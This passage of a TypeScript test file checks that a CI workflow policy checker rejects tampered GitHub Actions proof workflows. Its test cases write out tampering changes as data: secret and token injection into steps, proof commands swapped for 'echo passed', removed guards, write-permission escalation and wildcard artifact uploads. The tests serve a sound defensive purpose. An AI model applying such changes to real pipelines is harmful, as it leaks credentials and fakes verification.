        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'Cold-cache actual APR managed construction and pin proof',
        ).run += ' --live';
      },
    ],
    [
      'other credential spelling',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'Cold-cache actual APR managed construction and pin proof',
        ).env.GITHUB_TOKEN = '${{ github.token }}';
      },
    ],
    [
      'provider credential',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'Cold-cache actual APR managed construction and pin proof',
        ).env.KEY = '${{ secrets.PROVIDER_KEY }}';
      },
    ],
    [
      'extra executable step',
      (w: any) => {
        w.jobs['install-proof'].steps.push({ run: 'echo extra' });
      },
    ],
    [
      'S2 proof removed',
      (w: any) => {
        w.jobs['install-proof'].steps = w.jobs['install-proof'].steps.filter(
          (step: any) => step.name !== 'CR1-S2 durable Solus context authority proof',
        );
      },
    ],
    [
      'S2 credential injection',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'CR1-S2 durable Solus context authority proof',
        ).env.GH_TOKEN = '${{ github.token }}';
      },
    ],
    [
      'S2 substitute command',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'CR1-S2 durable Solus context authority proof',
        ).run = 'echo passed';
      },
    ],
    [
      'S4 proof removed',
      (w: any) => {
        w.jobs['install-proof'].steps = w.jobs['install-proof'].steps.filter(
          (step: any) =>
            step.name !== 'CR1-S4 actual restored Solus Host review and successor proof',
        );
      },
    ],
    [
      'S4 credential injection',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) =>
            step.name === 'CR1-S4 actual restored Solus Host review and successor proof',
        ).env.GH_TOKEN = '${{ github.token }}';
      },
    ],
    [
      'S4 substitute command',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) =>
            step.name === 'CR1-S4 actual restored Solus Host review and successor proof',
        ).run = 'echo passed';
      },
    ],
    [
      'S4 collect mode bypass',
      (w: any) => {
        delete w.jobs['install-proof'].steps.find(
          (step: any) =>
            step.name === 'CR1-S4 actual restored Solus Host review and successor proof',
        ).if;
      },
    ],
    [
      'V2 proof removed',
      (w: any) => {
        w.jobs['install-proof'].steps = w.jobs['install-proof'].steps.filter(
          (step: any) => step.name !== 'CR1-V2 actual Solus economics and prefix evidence proof',
        );
      },
    ],
    [
      'V2 credential injection',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'CR1-V2 actual Solus economics and prefix evidence proof',
        ).env.GH_TOKEN = '${{ github.token }}';
      },
    ],
    [
      'V2 substitute framework/AOT command',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'CR1-V2 actual Solus economics and prefix evidence proof',
        ).run = 'bash runtime/scripts/verify-r6-economics.sh all';
      },
    ],
    [
      'V2 audit dependency removed',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'CR1-V2 actual Solus economics and prefix evidence proof',
        ).run = 'bash runtime/scripts/verify-r6-economics.sh managed';
      },
    ],
    [
      'V2 collect mode bypass',
      (w: any) => {
        delete w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'CR1-V2 actual Solus economics and prefix evidence proof',
        ).if;
      },
    ],
    [
      'V3 proof removed',
      (w: any) => {
        w.jobs['install-proof'].steps = w.jobs['install-proof'].steps.filter(
          (step: any) => step.name !== 'CR1-V3 actual managed review capacity proof',
        );
      },
    ],
    [
      'V3 credential injection',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'CR1-V3 actual managed review capacity proof',
        ).env.GH_TOKEN = '${{ github.token }}';
      },
    ],
    [
      'V3 substitute command',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'CR1-V3 actual managed review capacity proof',
        ).run = 'echo passed';
      },
    ],
    [
      'V3 collect mode bypass',
      (w: any) => {
        delete w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'CR1-V3 actual managed review capacity proof',
        ).if;
      },
    ],
  ])('rejects %s without weakening historical secret routes', (_label, mutate) => {
    const workflowsRoot = copiedWorkflowsRoot();
    const candidate = path.join(workflowsRoot, 'solus-agent-package-proof.yml');
    const value = parse(fs.readFileSync(candidate, 'utf8'));
    mutate(value);
    fs.writeFileSync(candidate, stringify(value));
    expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/solus-agent-install-route/u);
  });

  test('historical policy remains valid when the one-time installer is absent', () => {
    const workflowsRoot = copiedWorkflowsRoot();
    fs.unlinkSync(path.join(workflowsRoot, 'solus-agent-package-proof.yml'));
    expect(() => checkR4TrustedProof({ workflowsRoot })).not.toThrow();
  });
});

describe('fixed registry dependency readback policy', () => {
  const step = (w: any, name: string) =>
    w.jobs['install-proof'].steps.find((s: any) => s.name === name);
  test('admits only the complete exact reviewed route', () => {
    expect(() => checkR4TrustedProof({ workflowsRoot: copiedWorkflowsRoot() })).not.toThrow();
  });
  const changes: [string, (w: any) => void][] = [
    [
      'write authority',
      (w) => {
        w.permissions.packages = 'write';
      },
    ],
    [
      'unbound workflow source',
      (w) => {
        delete step(w, 'Read back only the five published private registry packages').env
          .WORKFLOW_HEAD;
      },
    ],
    [
      'unconditional private reads',
      (w) => {
        step(w, 'Read back only the five published private registry packages').if = 'true';
      },
    ],
    [
      'wildcard artifact',
      (w) => {
        step(w, 'Retain only the closed registry byte-proof manifest').with.path =
          '${{ runner.temp }}/**';
      },
    ],
    [
      'extended retention',
      (w) => {
        step(w, 'Retain only the closed registry byte-proof manifest').with['retention-days'] = 2;
      },
    ],
    [
      'collect restore overlaps',
      (w) => {
        step(w, 'Cold-cache actual APR managed construction and pin proof').if =
          "inputs.mode != 'network-prerequisite'";
      },
    ],
    [
      'identity artifact overlaps',
      (w) => {
        step(w, 'Retain only sanitized identity and lock metadata').if =
          "inputs.mode != 'network-prerequisite' && inputs.mode != 'composite-action'";
      },
    ],
  ];
  test.each(changes)('rejects %s', (_name, change) => {
    const workflowsRoot = copiedWorkflowsRoot(),
      file = path.join(workflowsRoot, 'solus-agent-package-proof.yml');
    const value = parse(fs.readFileSync(file, 'utf8'));
    change(value);
    fs.writeFileSync(file, stringify(value));
    expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/solus-agent-install-route/u);
  });
});

// Exercise the repository's actual closed-route policy, including its existing
// secret and artifact inventory, rather than a second permissive predicate.
describe('L1 logging registry proof closed route', () => {
  const route = 'solus-logging-registry-proof.yml';
  test('admits the exact reviewed metadata-only route', () => {
    expect(() => checkR4TrustedProof({ workflowsRoot: copiedWorkflowsRoot() })).not.toThrow();
  });
  test('preserves policy compatibility when the optional route is absent', () => {
    const workflowsRoot = copiedWorkflowsRoot();
    fs.unlinkSync(path.join(workflowsRoot, route));
    expect(() => checkR4TrustedProof({ workflowsRoot })).not.toThrow();
  });
  const mutations: [string, (w: any) => void][] = [
    [
      'automatic event',
      (w) => {
        w.on.push = null;
      },
    ],
    [
      'main guard removed',
      (w) => {
        w.jobs.prove.steps[0].run = w.jobs.prove.steps[0].run.replace(
          'test "$GITHUB_REF" = refs/heads/main\n',
          '',
        );
      },
    ],
    [
      'repository guard widened',
      (w) => {
        w.jobs.prove.steps[0].run = w.jobs.prove.steps[0].run.replace(
          'SolusQuest/agentic-pr-review:1263978368',
          '*',
        );
      },
    ],
    [
      'workflow SHA unbound',
      (w) => {
        delete w.jobs.prove.steps[0].env.WORKFLOW_SHA;
      },
    ],
    [
      'expected SHA guard removed',
      (w) => {
        w.jobs.prove.steps[0].run = w.jobs.prove.steps[0].run.replace(
          'test "$GITHUB_SHA" = "$EXPECTED"\n',
          '',
        );
      },
    ],
    [
      'package write',
      (w) => {
        w.permissions.packages = 'write';
      },
    ],
    [
      'extra authority',
      (w) => {
        w.permissions['id-token'] = 'write';
      },
    ],
    [
      'job write override',
      (w) => {
        w.jobs.prove.permissions = { contents: 'write' };
      },
    ],
    [
      'source substituted',
      (w) => {
        w.jobs.prove.steps[2].with.ref = 'main';
      },
    ],
    [
      'shallow source',
      (w) => {
        w.jobs.prove.steps[2].with['fetch-depth'] = 1;
      },
    ],
    [
      'persisted checkout credential',
      (w) => {
        w.jobs.prove.steps[1].with['persist-credentials'] = true;
      },
    ],
    [
      'Api history guard removed',
      (w) => {
        w.jobs.prove.steps[3].run = 'true';
      },
    ],
    [
      'token moved',
      (w) => {
        w.env = w.jobs.prove.steps[7].env;
        delete w.jobs.prove.steps[7].env;
      },
    ],
    [
      'extra token expression',
      (w) => {
        w.jobs.prove.steps[0].env.EXTRA = '${{ secrets.GITHUB_TOKEN }}';
      },
    ],
    [
      'new bearer scope',
      (w) => {
        w.jobs.prove.steps[7].run = w.jobs.prove.steps[7].run.replace('%3Apull', '%3Apull%2Cpush');
      },
    ],
    [
      'arbitrary report path',
      (w) => {
        w.jobs.prove.steps[7].env.SOLUS_PROOF_REPORT = '/tmp/arbitrary';
      },
    ],
    [
      'private binary artifact',
      (w) => {
        w.jobs.prove.steps[8].with.path = 'solus-source/**/*.nupkg';
      },
    ],
    [
      'artifact wildcard',
      (w) => {
        w.jobs.prove.steps[8].with.path = '${{ runner.temp }}/**';
      },
    ],
    [
      'extended retention',
      (w) => {
        w.jobs.prove.steps[8].with['retention-days'] = 90;
      },
    ],
    [
      'extra artifact',
      (w) => {
        w.jobs.prove.steps.push(structuredClone(w.jobs.prove.steps[8]));
      },
    ],
    [
      'extra job',
      (w) => {
        w.jobs.extra = structuredClone(w.jobs.prove);
      },
    ],
    [
      'mutable action',
      (w) => {
        w.jobs.prove.steps[1].uses = 'actions/checkout@v4';
      },
    ],
    [
      'fixed helper drift',
      (w) => {
        w.jobs.prove.steps[7].run = w.jobs.prove.steps[7].run.replace(
          'consumer-proof.mjs',
          'other.mjs',
        );
      },
    ],
  ];
  test.each(mutations)('rejects %s', (_name, mutate) => {
    const workflowsRoot = copiedWorkflowsRoot();
    const candidate = path.join(workflowsRoot, route);
    const value = parse(fs.readFileSync(candidate, 'utf8'));
    mutate(value);
    fs.writeFileSync(candidate, stringify(value));
    expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/logging-registry-proof-route/u);
  });
  test('does not admit a renamed route owner', () => {
    const workflowsRoot = copiedWorkflowsRoot();
    fs.renameSync(
      path.join(workflowsRoot, route),
      path.join(workflowsRoot, 'other-logging-proof.yml'),
    );
    expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/repository-alternate-route/u);
  });
});
